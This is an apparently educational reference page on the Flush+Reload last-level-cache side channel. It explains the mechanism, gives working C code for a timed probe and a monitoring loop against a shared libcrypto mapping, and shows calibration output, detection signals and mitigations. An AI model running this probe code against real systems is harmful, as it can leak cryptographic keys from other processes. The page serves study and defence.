# Flush+Reload

> Time the reload of a *shared* cache line to learn whether a victim touched it — a high-resolution, low-noise last-level-cache side channel.

## Mechanism

!!! note "Why it works"
    A modern CPU's last-level cache (LLC) is **inclusive** and **shared** across
    cores. Two processes that map the same physical page (a shared library, a
    memory-mapped file, a deduplicated page) share the *same* cache lines for
    that page. `clflush` evicts a line from the **entire** cache hierarchy, not
    just the local core. So the attacker can:

    1. Flush a chosen line out of the LLC (so every core misses on it).
    2. Wait while the victim runs.
    3. Reload the line and **time** the access.

    A fast reload (~50–100 cycles) means the line was served from cache —
    *someone brought it back*, i.e. the victim accessed it. A slow reload
    (~200–300+ cycles) means it was fetched from DRAM — the victim did **not**
    touch it. The invariant being exploited: *cache state is a shared, observable
    side effect of another process's memory accesses.*

The signal is sharp because it targets the LLC (visible cross-core) and uses
`clflush`, which gives a clean flushed→reloaded transition with little noise —
hence "high resolution, low noise". It famously recovers >98% of an RSA private
key in a single GnuPG signing round by watching the square/multiply code lines.

## Walkthrough

The two primitives are an accurate timer (`rdtsc`/`rdtscp`) and `clflush`.

```c
// gcc -O2 flushreload.c -o fr   (x86-64)
#include <stdint.h>
#include <x86intrin.h>   // __rdtscp, _mm_clflush

static inline uint64_t probe(const void *addr) {
    unsigned aux;
    uint64_t t0 = __rdtscp(&aux);          // serialized read of TSC
    (void)*(volatile char *)addr;          // the timed access
    uint64_t t1 = __rdtscp(&aux);
    _mm_clflush(addr);                      // flush for the next round
    return t1 - t0;                         // cycles
}
```

To monitor a victim, `mmap` the shared object the victim also maps (so the
physical page — and its cache lines — are shared), pick the line of interest, and
loop flush → wait → reload:

```c
int fd = open("/usr/lib/x86_64-linux-gnu/libcrypto.so.3", O_RDONLY);
size_t len = lseek(fd, 0, SEEK_END);
char *base = mmap(NULL, len, PROT_READ, MAP_SHARED, fd, 0);  // shared mapping

char *target = base + OFFSET_OF_SQUARE_FUNC;  // a code line in the victim path
for (;;) {
    _mm_clflush(target);
    nanosleep(&slot, NULL);        // give the victim a time slot to run
    uint64_t t = probe(target);    // fast => victim executed that line
    if (t < THRESHOLD) record_hit();
}
```

Calibrate `THRESHOLD` first — sample cached vs. uncached reload times and pick the
valley between the two peaks:

```text
$ ./fr --calibrate
cached   reload: ~78 cycles (P50)
uncached reload: ~255 cycles (P50)
threshold chosen: 150 cycles
```

??? example "Histogram from a calibration run (collapsed)"
    ```text
    cycles  count
     64 ████████████████████ 4021     <- L1/L2/LLC hit (victim touched it)
     80 ███████████ 2210
    ...
    240 █████ 980                      <- DRAM (victim did not touch it)
    272 ████████ 1500
    threshold = 150  (the valley)
    ```

Because the channel is so clean, a sequence of monitored lines (e.g. the
square, reduce, and multiply routines) reconstructs the victim's control-flow
trace and thus secret-dependent branches.

## Detection

- **HPC monitoring:** abnormally high `cache-misses` / `LLC-load-misses` and
  heavy `clflush` retirement. `perf stat -e cache-misses,L1-dcache-load-misses`
  on a suspect process shows the imbalance.
- Tight `rdtsc`+`clflush` loops are a strong behavioral signature; some EDR/CPU
  features (e.g. Intel PMU-based detectors) flag them.

## Mitigation

- Avoid memory sharing of secret-dependent code/data (disable page dedup / KSM
  across trust boundaries; `MADV_UNMERGEABLE`).
- Constant-time code: no secret-dependent memory addresses or branches, so the
  accessed cache lines are independent of the secret.
- Restrict `clflush` / high-resolution timers in sandboxes (e.g. browsers
  coarsened `performance.now()` and removed `SharedArrayBuffer` timers post-Spectre).

## References

- Yuval Yarom, Katrina Falkner. *FLUSH+RELOAD: A High Resolution, Low Noise, L3
  Cache Side-Channel Attack.* USENIX Security 2014 —
  <https://www.usenix.org/conference/usenixsecurity14/technical-sessions/presentation/yarom>
- Full paper (IACR ePrint 2013/448) — <https://eprint.iacr.org/2013/448>
